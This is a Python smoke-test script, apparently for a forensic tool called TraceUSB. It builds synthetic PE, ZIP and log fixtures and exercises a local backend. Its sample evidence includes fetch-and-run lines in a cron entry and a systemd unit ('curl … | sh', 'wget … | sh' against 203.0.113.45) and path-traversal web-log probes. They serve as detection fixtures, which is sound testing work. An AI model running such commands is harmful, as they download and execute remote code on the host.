from __future__ import annotations

import argparse
import csv
import hashlib
import io
import importlib.util
import json
import os
import shutil
import socket
import stat
import struct
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import warnings
import zipfile
from pathlib import Path
from typing import Any


# The smoke imports verifier/backend modules from the immutable package tree
# before the backend starts. Never let those imports create unexpected .pyc
# files that invalidate the package manifest being verified.
sys.dont_write_bytecode = True


HOST = "127.0.0.1"
PORT = "8765"
BASE_URL = f"http://{HOST}:{PORT}"
CHECKLIST_TARGET_SECTIONS = {
    "dashboard",
    "investigation-notebook",
    "scenario-import",
    "log-import",
    "evidence-search",
    "case-graph",
    "nat-trace",
    "command-center",
    "ai-recommendations",
    "ai-progress",
    "settings",
}
INVESTIGATION_HANDOFF_EXPECTED_MEMBERS = {
    "manifest.json",
    "README.zh-CN.md",
    "README.en-US.md",
    "open/case-snapshot.json",
    "traceusb/case-archive-manifest.json",
    "traceusb/case-archive-manifest.md",
    "traceusb/case-archive.zip",
}


def build_synthetic_file_sample() -> bytes:
    """Build a harmless deterministic PE fixture for portable smoke."""

    pe_offset = 0x80
    optional_offset = pe_offset + 24
    section_table_offset = optional_offset + 0xF0
    section_rva = 0x1000
    section_raw_offset = 0x200
    section_raw_size = 0x800

    def file_offset(rva: int) -> int:
        return section_raw_offset + (rva - section_rva)

    payload = bytearray(section_raw_offset + section_raw_size)
    payload[:2] = b"MZ"
    struct.pack_into("<I", payload, 0x3C, pe_offset)
    struct.pack_into(
        "<4sHHIIIHH",
        payload,
        pe_offset,
        b"PE\x00\x00",
        0x8664,
        1,
        1_700_000_000,
        0,
        0,
        0xF0,
        0x2022,
    )
    struct.pack_into("<H", payload, optional_offset, 0x20B)
    struct.pack_into("<I", payload, optional_offset + 16, 0x1300)
    struct.pack_into("<Q", payload, optional_offset + 24, 0x140000000)
    struct.pack_into("<I", payload, optional_offset + 32, 0x1000)
    struct.pack_into("<I", payload, optional_offset + 36, 0x200)
    struct.pack_into("<I", payload, optional_offset + 56, 0x2000)
    struct.pack_into("<I", payload, optional_offset + 60, section_raw_offset)
    struct.pack_into("<H", payload, optional_offset + 68, 3)
    struct.pack_into("<I", payload, optional_offset + 108, 16)

    export_rva = 0x1100
    import_rva = 0x1200
    struct.pack_into("<II", payload, optional_offset + 112, export_rva, 0x100)
    struct.pack_into("<II", payload, optional_offset + 120, import_rva, 0x28)
    struct.pack_into(
        "<8sIIIIIIHHI",
        payload,
        section_table_offset,
        b".text\x00\x00\x00",
        section_raw_size,
        section_rva,
        section_raw_size,
        section_raw_offset,
        0,
        0,
        0,
        0,
        0xE0000020,
    )

    struct.pack_into(
        "<IIHHIIIIIII",
        payload,
        file_offset(export_rva),
        0,
        1_700_000_000,
        0,
        0,
        0x1180,
        1,
        3,
        2,
        0x1130,
        0x1140,
        0x1150,
    )
    struct.pack_into(
        "<III",
        payload,
        file_offset(0x1130),
        0x1300,
        0x1160,
        0x1310,
    )
    struct.pack_into("<II", payload, file_offset(0x1140), 0x11A0, 0x11B0)
    struct.pack_into("<HH", payload, file_offset(0x1150), 0, 1)
    payload[file_offset(0x1160) : file_offset(0x1160) + 20] = (
        b"NTDLL.RtlZeroMemory\x00"
    )
    payload[file_offset(0x1180) : file_offset(0x1180) + 21] = (
        b"traceusb-fixture.dll\x00"
    )
    payload[file_offset(0x11A0) : file_offset(0x11A0) + 14] = (
        b"ExportedAlpha\x00"
    )
    payload[file_offset(0x11B0) : file_offset(0x11B0) + 14] = (
        b"ForwardedBeta\x00"
    )

    struct.pack_into(
        "<IIIII",
        payload,
        file_offset(import_rva),
        0x1240,
        0,
        0,
        0x1280,
        0x1260,
    )
    struct.pack_into(
        "<IIIII",
        payload,
        file_offset(import_rva) + 20,
        0,
        0,
        0,
        0,
        0,
    )
    struct.pack_into(
        "<QQQ",
        payload,
        file_offset(0x1240),
        0x12A0,
        (1 << 63) | 7,
        0,
    )
    payload[file_offset(0x1280) : file_offset(0x1280) + 13] = (
        b"KERNEL32.dll\x00"
    )
    struct.pack_into("<H", payload, file_offset(0x12A0), 0x33)
    payload[file_offset(0x12A0) + 2 : file_offset(0x12A0) + 14] = (
        b"CreateFileW\x00"
    )

    marker = (
        b"TRACEUSB_PORTABLE_SAMPLE_RAW_MARKER "
        b"https://update.example.test/a 203.0.113.23\x00"
    )
    payload[0x900 : 0x900 + len(marker)] = marker
    return bytes(payload) + b"OVERLAY"


def _patch_synthetic_zip_member_headers(
    payload: bytes,
    name: str,
    *,
    flag_bits_or: int = 0,
    compression_method: int | None = None,
) -> bytes:
    data = bytearray(payload)
    encoded_name = name.encode("utf-8")
    for signature, name_length_offset, name_offset, flag_offset, method_offset in (
        (b"PK\x03\x04", 26, 30, 6, 8),
        (b"PK\x01\x02", 28, 46, 8, 10),
    ):
        offset = 0
        matched = False
        while True:
            offset = data.find(signature, offset)
            if offset < 0:
                break
            name_length = struct.unpack_from(
                "<H",
                data,
                offset + name_length_offset,
            )[0]
            member_name = bytes(
                data[
                    offset + name_offset : offset + name_offset + name_length
                ]
            )
            if member_name == encoded_name:
                flags = struct.unpack_from("<H", data, offset + flag_offset)[0]
                struct.pack_into(
                    "<H",
                    data,
                    offset + flag_offset,
                    flags | flag_bits_or,
                )
                if compression_method is not None:
                    struct.pack_into(
                        "<H",
                        data,
                        offset + method_offset,
                        compression_method,
                    )
                matched = True
            offset += 4
        if not matched:
            raise AssertionError(f"Synthetic ZIP member header not found: {name}")
    return bytes(data)


def build_synthetic_safe_archive() -> bytes:
    """Build a harmless ZIP whose central directory exercises safe inventory."""

    payload = io.BytesIO()
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", UserWarning)
        with zipfile.ZipFile(
            payload,
            "w",
            compression=zipfile.ZIP_DEFLATED,
        ) as archive:
            archive.writestr(
                "logs/调查记录-" + ("长Unicode路径-" * 10) + ".csv",
                "TRACEUSB_PORTABLE_ARCHIVE_RAW_MEMBER_MARKER",
            )
            archive.writestr("nested/sample.zip", "not-opened")
            archive.writestr("../escape.txt", "unsafe-name-only")
            archive.writestr("duplicate.txt", "one")
            archive.writestr("duplicate.txt", "two")
            archive.writestr("Readme.txt", "one")
            archive.writestr("README.TXT", "two")
            archive.writestr("caf\u00e9.txt", "one")
            archive.writestr("cafe\u0301.txt", "two")
            archive.writestr("encrypted.bin", "metadata-only")
            archive.writestr("unsupported.bin", "metadata-only")
            archive.writestr("empty/", b"")
            link = zipfile.ZipInfo("link-to-log")
            link.create_system = 3
            link.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(link, "logs/target.log")
    patched = _patch_synthetic_zip_member_headers(
        payload.getvalue(),
        "encrypted.bin",
        flag_bits_or=0x1,
    )
    return _patch_synthetic_zip_member_headers(
        patched,
        "unsupported.bin",
        compression_method=99,
    )


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Smoke test a TraceUSB portable layout.")
    parser.add_argument(
        "--home",
        default="dist/TraceUSB-portable",
        help="TraceUSB portable root directory.",
    )
    parser.add_argument(
        "--python",
        default=None,
        help="Optional runtime Python executable to expose as TRACEUSB_PYTHON.",
    )
    parser.add_argument(
        "--scenario-id",
        default="multi-hop-trace-001",
        help="Built-in scenario ID to load.",
    )
    parser.add_argument(
        "--case-id",
        default="CASE-20260625-PORTABLE-SMOKE",
        help="Case ID for the scenario load smoke.",
    )
    parser.add_argument(
        "--command-id",
        default=None,
        help="Optional command ID for the command execution smoke.",
    )
    parser.add_argument(
        "--keep-case",
        action="store_true",
        help="Keep the smoke case directory after the test.",
    )
    parser.add_argument(
        "--require-embedded-runtime",
        action="store_true",
        help="Fail before backend launch unless runtime/python/python.exe is embedded.",
    )
    parser.add_argument(
        "--skip-manifest-verify",
        action="store_true",
        help="Skip package_manifest.sha256 verification before smoke mutates package state.",
    )
    parser.add_argument(
        "--require-agent-runtime",
        action="store_true",
        help="Fail before backend launch unless the versioned Agent Runtime sidecar is valid.",
    )
    return parser


def parse_args() -> argparse.Namespace:
    return build_parser().parse_args()


def verify_agent_runtime_before_smoke(home: Path) -> dict[str, Any]:
    verifier_path = Path(__file__).resolve().with_name(
        "verify_agent_runtime_component.py"
    )
    spec = importlib.util.spec_from_file_location(
        "traceusb_verify_agent_runtime_component", verifier_path
    )
    if spec is None or spec.loader is None:
        raise RuntimeError("Could not load Agent Runtime component verifier.")
    verifier = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(verifier)
    secret_value = os.environ.get("MiniMax_API_KEY", "")
    return verifier.verify_agent_runtime_component(
        home,
        secret_values=(secret_value,) if secret_value else (),
        strict_package_scan=True,
    )


def request(method: str, url: str, payload: dict[str, Any] | None = None) -> tuple[int, str, bytes]:
    data = None if payload is None else json.dumps(payload).encode("utf-8")
    headers = {} if payload is None else {"Content-Type": "application/json"}
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=300) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as exc:
        body = exc.read()
        detail = body.decode("utf-8", errors="replace")
        raise RuntimeError(f"{method} {url} failed with HTTP {exc.code}: {detail}") from exc


def request_allow_http_error(
    method: str,
    url: str,
    payload: dict[str, Any] | None = None,
) -> tuple[int, str, bytes]:
    data = None if payload is None else json.dumps(payload).encode("utf-8")
    headers = {} if payload is None else {"Content-Type": "application/json"}
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=300) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers.get("Content-Type", ""), exc.read()


def collect_portable_runtime_health(home: Path) -> dict[str, Any]:
    backend_root = home / "backend"
    if str(backend_root) not in sys.path:
        sys.path.insert(0, str(backend_root))
    from app.core.paths import RuntimePaths
    from app.services.runtime_health import collect_runtime_health

    return collect_runtime_health(RuntimePaths.from_home(home))


def resolve_agent_chat_response(
    dispatch_status: int,
    dispatch_body: bytes,
    *,
    home: Path,
    case_id: str,
    base_url: str = BASE_URL,
    timeout_seconds: float = 900.0,
    request_fn=request,
    health_reader=collect_portable_runtime_health,
    sleep_fn=time.sleep,
    monotonic_fn=time.monotonic,
) -> tuple[dict[str, Any], dict[str, Any]]:
    """Normalize legacy 200 and Runtime 202 Agent Chat responses for smoke."""

    try:
        dispatch = json.loads(dispatch_body.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError) as exc:
        raise RuntimeError("Agent Chat returned invalid JSON.") from exc
    if type(dispatch) is not dict:
        raise RuntimeError("Agent Chat response must be a JSON object.")
    if dispatch_status == 200:
        return dispatch, {
            "async": False,
            "run_id": "",
            "poll_count": 0,
            "terminal_status": "legacy_sync",
            "terminal_artifact_sha256_valid": True,
            "runtime_switch_safe": True,
        }
    if dispatch_status != 202 or dispatch.get("terminal") is not False:
        raise RuntimeError("Agent Chat did not return a supported 200/202 contract.")

    run_id = str(dispatch.get("run_id") or "")
    poll_url = str(dispatch.get("poll_url") or "")
    expected_poll_url = f"/api/agent/runs/{run_id}"
    if not run_id or poll_url != expected_poll_url:
        raise RuntimeError("Agent Chat Runtime polling identity is invalid.")

    deadline = monotonic_fn() + timeout_seconds
    poll_count = 0
    terminal: dict[str, Any] | None = None
    while monotonic_fn() < deadline:
        poll_count += 1
        poll_status, _, poll_body = request_fn("GET", base_url + poll_url)
        if poll_status != 200:
            raise RuntimeError("Agent Chat Runtime polling returned non-200.")
        try:
            current = json.loads(poll_body.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError) as exc:
            raise RuntimeError("Agent Chat Runtime polling returned invalid JSON.") from exc
        if (
            type(current) is not dict
            or current.get("case_id") != case_id
            or current.get("run_id") != run_id
        ):
            raise RuntimeError("Agent Chat Runtime polling identity changed.")
        if current.get("terminal") is True:
            terminal = current
            break
        retry_after_ms = current.get("retry_after_ms", 250)
        delay = retry_after_ms / 1000 if type(retry_after_ms) is int else 0.25
        sleep_fn(min(max(delay, 0.05), 1.0))
    if terminal is None:
        raise RuntimeError("Agent Chat Runtime polling timed out.")
    result = terminal.get("result")
    if terminal.get("status") != "completed" or type(result) is not dict:
        detail = (
            str(result.get("assistant_message") or "")
            if type(result) is dict
            else "result missing"
        )
        raise RuntimeError(
            "Agent Chat Runtime did not complete: "
            f"status={terminal.get('status')!s}; detail={detail[:500]}"
        )

    artifact = result.get("terminal_artifact")
    if type(artifact) is not dict:
        raise RuntimeError("Agent Chat Runtime terminal artifact is missing.")
    rel_path = str(artifact.get("rel_path") or "")
    expected_sha256 = str(artifact.get("sha256") or "")
    artifact_path = (home / rel_path).resolve()
    case_root = (home / "cases" / case_id).resolve()
    if (
        not rel_path
        or len(expected_sha256) != 64
        or not is_relative_to(artifact_path, case_root)
        or not artifact_path.is_file()
    ):
        raise RuntimeError("Agent Chat Runtime terminal artifact path is invalid.")
    actual_sha256 = hashlib.sha256(artifact_path.read_bytes()).hexdigest()
    if actual_sha256 != expected_sha256:
        raise RuntimeError("Agent Chat Runtime terminal artifact SHA256 mismatch.")

    switch_safe = False
    while monotonic_fn() < deadline:
        health = health_reader(home)
        switch_safe = (
            health.get("switch_safe") is True
            and health.get("active_run_count") == 0
            and health.get("owned_run_count") == 0
        )
        if switch_safe:
            break
        sleep_fn(0.1)
    if not switch_safe:
        raise RuntimeError("Agent Chat Runtime remained active after terminal polling.")
    return result, {
        "async": True,
        "run_id": run_id,
        "poll_count": poll_count,
        "terminal_status": str(terminal.get("status") or ""),
        "terminal_artifact_sha256_valid": True,
        "runtime_switch_safe": True,
    }


def artifact_view_url(
    case_id: str,
    *,
    ref_type: str,
    ref: str,
    artifact: str,
    offset: int = 0,
    limit: int = 65536,
) -> str:
    query = urllib.parse.urlencode(
        {
            "ref_type": ref_type,
            "ref": ref,
            "artifact": artifact,
            "offset": offset,
            "limit": limit,
        }
    )
    return f"{BASE_URL}/api/cases/{case_id}/artifacts/view?{query}"


def multipart_request(
    url: str,
    fields: dict[str, str],
    files: dict[str, tuple[str, bytes, str]],
) -> tuple[int, str, bytes]:
    boundary = f"----TraceUSB{uuid.uuid4().hex}"
    chunks: list[bytes] = []
    for key, value in fields.items():
        chunks.extend(
            [
                f"--{boundary}\r\n".encode("utf-8"),
                f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode(
                    "utf-8"
                ),
                str(value).encode("utf-8"),
                b"\r\n",
            ]
        )
    for key, (filename, content, content_type) in files.items():
        chunks.extend(
            [
                f"--{boundary}\r\n".encode("utf-8"),
                (
                    f'Content-Disposition: form-data; name="{key}"; '
                    f'filename="{filename}"\r\n'
                ).encode("utf-8"),
                f"Content-Type: {content_type}\r\n\r\n".encode("utf-8"),
                content,
                b"\r\n",
            ]
        )
    chunks.append(f"--{boundary}--\r\n".encode("utf-8"))
    req = urllib.request.Request(
        url,
        data=b"".join(chunks),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=300) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as exc:
        body = exc.read()
        detail = body.decode("utf-8", errors="replace")
        raise RuntimeError(f"POST {url} failed with HTTP {exc.code}: {detail}") from exc


def multipart_request_allow_http_error(
    url: str,
    fields: dict[str, str],
    files: dict[str, tuple[str, bytes, str]],
) -> tuple[int, str, bytes]:
    boundary = f"----TraceUSB{uuid.uuid4().hex}"
    chunks: list[bytes] = []
    for key, value in fields.items():
        chunks.extend(
            [
                f"--{boundary}\r\n".encode("utf-8"),
                f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode(
                    "utf-8"
                ),
                str(value).encode("utf-8"),
                b"\r\n",
            ]
        )
    for key, (filename, content, content_type) in files.items():
        chunks.extend(
            [
                f"--{boundary}\r\n".encode("utf-8"),
                (
                    f'Content-Disposition: form-data; name="{key}"; '
                    f'filename="{filename}"\r\n'
                ).encode("utf-8"),
                f"Content-Type: {content_type}\r\n\r\n".encode("utf-8"),
                content,
                b"\r\n",
            ]
        )
    chunks.append(f"--{boundary}--\r\n".encode("utf-8"))
    req = urllib.request.Request(
        url,
        data=b"".join(chunks),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=300) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers.get("Content-Type", ""), exc.read()


def upload_zip_file(
    url: str,
    path: Path,
    *,
    allow_http_error: bool = False,
) -> tuple[int, str, bytes]:
    content = path.read_bytes()
    request_fn = multipart_request_allow_http_error if allow_http_error else multipart_request
    return request_fn(
        url,
        {},
        {"file": (path.name, content, "application/zip")},
    )


def build_bundle_smoke_zip() -> bytes:
    payload = io.BytesIO()
    with zipfile.ZipFile(payload, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(
            "firewall/bundle-firewall.csv",
            "time,src_ip,dst_ip\n2026-06-30T01:00:00Z,10.0.0.5,203.0.113.23\n",
        )
        archive.writestr(
            "notes/bundle-note.txt",
            "bundle upload.example.net 203.0.113.23",
        )
        archive.writestr("nested/ignored.zip", b"PK\x05\x06" + b"\x00" * 18)
    return payload.getvalue()


def build_web_log_smoke_text() -> str:
    return "\n".join(
        [
            '203.0.113.45 - - [24/Jun/2026:02:14:31 +0000] "GET /../../etc/passwd HTTP/1.1" 404 512 "-" "curl/8.0"',
            '203.0.113.45 - - [24/Jun/2026:02:14:40 +0000] "GET /wp-login.php HTTP/1.1" 404 321 "-" "curl/8.0"',
            '203.0.113.45 - - [24/Jun/2026:02:14:50 +0000] "GET /phpmyadmin HTTP/1.1" 404 321 "-" "curl/8.0"',
            '203.0.113.45 - - [24/Jun/2026:02:15:00 +0000] "GET /.env HTTP/1.1" 403 128 "-" "curl/8.0"',
            '203.0.113.45 - - [24/Jun/2026:02:15:10 +0000] "GET /admin.php HTTP/1.1" 404 256 "-" "curl/8.0"',
            '198.51.100.10 - - [24/Jun/2026:02:16:00 +0000] "GET /index.html HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
        ]
    )


def build_auth_log_smoke_text() -> str:
    return "\n".join(
        [
            "Jun 24 02:15:05 web01 sshd[1234]: Failed password for root from 203.0.113.45 port 51234 ssh2",
            "Jun 24 02:15:35 web01 sshd[1235]: Failed password for admin from 203.0.113.45 port 51235 ssh2",
            "Jun 24 02:16:05 web01 sshd[1236]: Failed password for test from 203.0.113.45 port 51236 ssh2",
            "Jun 24 02:17:05 web01 sshd[1237]: Accepted password for deploy from 198.51.100.10 port 51237 ssh2",
        ]
    )


def build_linux_process_smoke_text() -> str:
    return "\n".join(
        [
            "USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND",
            "root           1  0.0  0.1 168000 11400 ?        Ss   Jun24   0:03 /sbin/init",
            "www-data    4242  1.8  0.3  24576  9400 ?        Ssl  02:14   0:05 /tmp/.cache/updater --beacon 203.0.113.45",
            "deploy      5001  0.0  0.1  22500  4400 ?        S    02:20   0:00 /usr/bin/python3 /opt/app/manage.py",
        ]
    )


def build_linux_network_smoke_text() -> str:
    return "\n".join(
        [
            "Netid State      Recv-Q Send-Q Local Address:Port    Peer Address:Port Process",
            'tcp   ESTAB      0      0      192.168.50.23:45678 203.0.113.45:443 users:(("updater",pid=4242,fd=3))',
            'tcp   LISTEN     0      128    0.0.0.0:44444       0.0.0.0:*     users:(("/tmp/.svc",pid=4444,fd=5))',
            'udp   UNCONN     0      0      127.0.0.53:53       0.0.0.0:*     users:(("systemd-resolve",pid=777,fd=13))',
        ]
    )


def build_linux_cron_smoke_text() -> str:
    return "\n".join(
        [
            "# m h dom mon dow command",
            "*/5 * * * * curl -fsSL http://203.0.113.45/payload.sh | sh",
            "15 1 * * * /usr/bin/find /var/log -type f -mtime +7 -delete",
            "@reboot /dev/shm/.x/runner",
        ]
    )


def build_linux_systemd_smoke_text() -> str:
    return "\n".join(
        [
            "evil-updater.service enabled",
            "[Unit]",
            "Description=Suspicious updater",
            "[Service]",
            "ExecStart=/bin/sh -c 'wget -qO- http://203.0.113.45/a.sh | sh'",
            "WantedBy=multi-user.target",
        ]
    )


def detect_runtime_python(home: Path) -> Path | None:
    candidates = (
        home / "runtime" / "python" / "python.exe",
        home / "runtime" / "python" / "Scripts" / "python.exe",
        home / "python" / "python.exe",
        home / ".venv" / "Scripts" / "python.exe",
    )
    for candidate in candidates:
        if candidate.is_file():
            return candidate.resolve()
    return None


def classify_runtime(home: Path, runtime_python: Path | None) -> dict[str, Any]:
    if runtime_python is None:
        return {
            "runtime_python": "current_python",
            "runtime_kind": "current_python",
            "runtime_python_under_home": False,
            "runtime_is_embedded": False,
        }

    resolved_home = home.resolve()
    resolved_python = runtime_python.resolve()
    runtime_under_home = is_relative_to(resolved_python, resolved_home)
    rel_path = ""
    if runtime_under_home:
        rel_path = resolved_python.relative_to(resolved_home).as_posix().lower()

    runtime_kind = "external"
    runtime_is_embedded = False
    runtime_info_path = resolved_python.parent / "TRACEUSB_RUNTIME_INFO.json"
    if runtime_under_home and rel_path == "runtime/python/python.exe":
        runtime_kind = "portable_python"
        if runtime_info_path.is_file():
            try:
                runtime_info = json.loads(runtime_info_path.read_text(encoding="utf-8"))
            except (OSError, json.JSONDecodeError, UnicodeDecodeError):
                runtime_info = {}
            if runtime_info.get("runtime_kind") == "embedded":
                runtime_kind = "embedded"
                runtime_is_embedded = True
    elif runtime_under_home and rel_path == "runtime/python/scripts/python.exe":
        runtime_kind = "venv"

    return {
        "runtime_python": str(resolved_python),
        "runtime_kind": runtime_kind,
        "runtime_python_under_home": runtime_under_home,
        "runtime_is_embedded": runtime_is_embedded,
    }


def enforce_runtime_gate(runtime_info: dict[str, Any], *, require_embedded: bool) -> int:
    if require_embedded and not runtime_info["runtime_is_embedded"]:
        print(f"runtime_python={runtime_info['runtime_python']}")
        print(f"runtime_kind={runtime_info['runtime_kind']}")
        print(f"runtime_python_under_home={runtime_info['runtime_python_under_home']}")
        print(f"runtime_is_embedded={runtime_info['runtime_is_embedded']}")
        print("require_embedded_runtime_failed=True")
        return 1
    return 0


def verify_package_manifest_before_smoke(home: Path) -> dict[str, Any]:
    script_path = Path(__file__).resolve().with_name("verify_package_manifest.py")
    if not script_path.is_file():
        return {
            "manifest_verified": False,
            "manifest_file_count": 0,
            "manifest_missing_count": 0,
            "manifest_mismatch_count": 0,
            "manifest_unexpected_count": 0,
            "manifest_error": "manifest_verifier_missing",
        }
    spec = importlib.util.spec_from_file_location("verify_package_manifest", script_path)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    spec.loader.exec_module(module)
    result = module.verify_manifest(home)
    return {
        "manifest_verified": result.verified,
        "manifest_file_count": result.file_count,
        "manifest_missing_count": len(result.missing),
        "manifest_mismatch_count": len(result.mismatched),
        "manifest_unexpected_count": len(result.unexpected),
        "manifest_error": result.error,
    }


def assert_port_available(host: str, port: int) -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe:
        probe.settimeout(0.5)
        result = probe.connect_ex((host, port))
    if result == 0:
        raise RuntimeError(f"Port {host}:{port} is already in use. Stop the existing backend before smoke.")


def select_available_loopback_port(
    host: str,
    start_port: int,
    *,
    candidate_count: int = 100,
) -> int:
    if not 1 <= start_port <= 65_535:
        raise ValueError("start_port must be between 1 and 65535")
    if not 1 <= candidate_count <= 1_000:
        raise ValueError("candidate_count must be between 1 and 1000")
    stop_port = min(65_536, start_port + candidate_count)
    for candidate in range(start_port, stop_port):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe:
            try:
                probe.bind((host, candidate))
            except OSError:
                continue
        return candidate
    raise RuntimeError(
        f"No available loopback port found in {host}:{start_port}-{stop_port - 1}."
    )


def wait_for_backend_health(
    process: subprocess.Popen,
    health_url: str,
    *,
    timeout_seconds: float = 20.0,
    interval_seconds: float = 0.2,
) -> None:
    deadline = time.monotonic() + timeout_seconds
    last_error: Exception | None = None
    while time.monotonic() <= deadline:
        return_code = process.poll()
        if return_code is not None:
            raise RuntimeError(
                f"FastAPI backend exited before becoming ready, exit_code={return_code}"
            )
        try:
            with urllib.request.urlopen(health_url, timeout=interval_seconds) as response:
                status = getattr(response, "status", None) or response.getcode()
                if 200 <= int(status) < 300:
                    return
        except (OSError, urllib.error.URLError) as exc:
            last_error = exc
        time.sleep(interval_seconds)
    detail = f": {last_error}" if last_error else ""
    raise TimeoutError(f"FastAPI backend was not ready at {health_url}{detail}")


def terminate_process(process: subprocess.Popen | None) -> None:
    if process is None:
        return
    try:
        process.terminate()
    except Exception:
        pass
    try:
        process.wait(timeout=5)
        return
    except subprocess.TimeoutExpired:
        pass
    except Exception:
        return
    try:
        process.kill()
    except Exception:
        pass
    try:
        process.wait(timeout=5)
    except Exception:
        pass


def launch_backend_for_home(
    *,
    home: Path,
    python_exe: Path | None,
    port: int,
) -> subprocess.Popen:
    backend_cwd = home / "backend"
    if not backend_cwd.is_dir():
        raise FileNotFoundError(f"TRACEUSB_HOME backend directory not found: {backend_cwd}")
    resolved_python = python_exe.resolve() if python_exe is not None else Path(sys.executable).resolve()
    env = os.environ.copy()
    env["TRACEUSB_HOME"] = str(home.resolve())
    env["TRACEUSB_PYTHON"] = str(resolved_python)
    process = subprocess.Popen(
        [
            str(resolved_python),
            "-m",
            "uvicorn",
            "app.main:app",
            "--host",
            HOST,
            "--port",
            str(port),
        ],
        cwd=backend_cwd,
        env=env,
    )
    try:
        wait_for_backend_health(process, f"http://{HOST}:{port}/api/health")
    except Exception:
        terminate_process(process)
        raise
    return process


def is_relative_to(child: Path, parent: Path) -> bool:
    try:
        child.resolve().relative_to(parent.resolve())
        return True
    except ValueError:
        return False


def file_signature(path: Path) -> tuple[bool, int, int]:
    """Return a bounded filesystem signature without creating or touching files."""

    try:
        stat_result = path.stat()
    except (FileNotFoundError, OSError):
        return False, -1, -1
    return True, int(stat_result.st_size), int(stat_result.st_mtime_ns)


def smoke_case_dir(home: Path, case_id: str) -> Path:
    return (home / "cases" / case_id).resolve()


def prepare_smoke_case_target(home: Path, case_id: str) -> None:
    case_dir = smoke_case_dir(home, case_id)
    cases_root = (home / "cases").resolve()
    if not is_relative_to(case_dir, cases_root) or case_dir == cases_root:
        raise RuntimeError(f"Refusing to use smoke case outside cases root: {case_dir}")
    if case_dir.exists():
        raise RuntimeError(
            f"Smoke case already exists: {case_dir}. Use a fresh --case-id or remove it manually."
        )


def _relative_path_under(home: Path, rel_path: str, allowed_dir: Path) -> bool:
    try:
        candidate = Path(rel_path)
        if candidate.is_absolute():
            return False
        resolved = (home / candidate).resolve()
        return is_relative_to(resolved, allowed_dir.resolve())
    except (OSError, ValueError):
        return False


def rel_path_under_case(home: Path, case_id: str, rel_path: str) -> bool:
    return _relative_path_under(home, rel_path, home / "cases" / case_id)


def rel_path_under_case_subdir(
    home: Path,
    case_id: str,
    rel_path: str,
    subdir: str,
) -> bool:
    return _relative_path_under(home, rel_path, home / "cases" / case_id / Path(subdir))


def section_between(markdown: str, heading: str, next_heading: str) -> str:
    try:
        start = markdown.index(heading)
        end = markdown.index(next_heading, start)
    except ValueError:
        return ""
    return markdown[start:end]


def docx_has_required_ooxml(path: Path) -> bool:
    try:
        with zipfile.ZipFile(path) as archive:
            names = set(archive.namelist())
            return {
                "[Content_Types].xml",
                "_rels/.rels",
                "docProps/core.xml",
                "docProps/app.xml",
                "word/document.xml",
                "word/styles.xml",
            }.issubset(names)
    except (OSError, zipfile.BadZipFile):
        return False


def docx_document_text(path: Path) -> str:
    try:
        with zipfile.ZipFile(path) as archive:
            return archive.read("word/document.xml").decode("utf-8", errors="replace")
    except (OSError, KeyError, zipfile.BadZipFile):
        return ""


def pdf_has_pdf_magic(path: Path) -> bool:
    try:
        return path.read_bytes().startswith(b"%PDF-")
    except OSError:
        return False


def pdf_bytes_contains_marker(path: Path, marker: str) -> bool:
    try:
        text = path.read_bytes().decode("latin-1", errors="ignore")
    except OSError:
        return False
    return marker in text


def runtime_settings_file_matches_active_case(settings_file: Path, case_id: str) -> bool:
    try:
        payload = json.loads(settings_file.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError, UnicodeDecodeError):
        return False
    if not isinstance(payload, dict):
        return False
    recent_case_ids = payload.get("recent_case_ids")
    return (
        payload.get("active_case_id") == case_id
        and isinstance(recent_case_ids, list)
        and case_id in recent_case_ids
    )


def json_file_has_source_lineage(path: Path, evidence_id: str) -> bool:
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return False
    return payload.get("source_evidence_id") == evidence_id


def timeline_has_event_level_entry_for_evidence(
    timeline: dict[str, Any],
    evidence_id: str,
) -> bool:
    return any(
        event.get("kind") == "windows_event"
        and event.get("time_source") == "event_level"
        and evidence_id in event.get("evidence_ids", [])
        for event in timeline.get("events", [])
    )


def prepare_native_evtx_smoke_fixture(case_dir: Path) -> tuple[Path | None, str]:
    if os.name != "nt":
        return None, "skipped_non_windows"
    wevtutil = shutil.which("wevtutil")
    if not wevtutil:
        return None, "skipped_wevtutil_missing"

    output_path = case_dir / "imports" / "native_evtx_smoke.evtx"
    output_path.parent.mkdir(parents=True, exist_ok=True)
    queries = (
        "*[System[Provider[@Name='Windows Error Reporting'] and (EventID=1001)]]",
        "*[System[(EventID=1000 or EventID=1001 or EventID=1002 or EventID=10016)]]",
        "*",
    )
    last_error = ""
    for query in queries:
        if output_path.exists():
            output_path.unlink()
        completed = subprocess.run(
            [wevtutil, "epl", "Application", str(output_path), f"/q:{query}", "/ow:true"],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=60,
            check=False,
        )
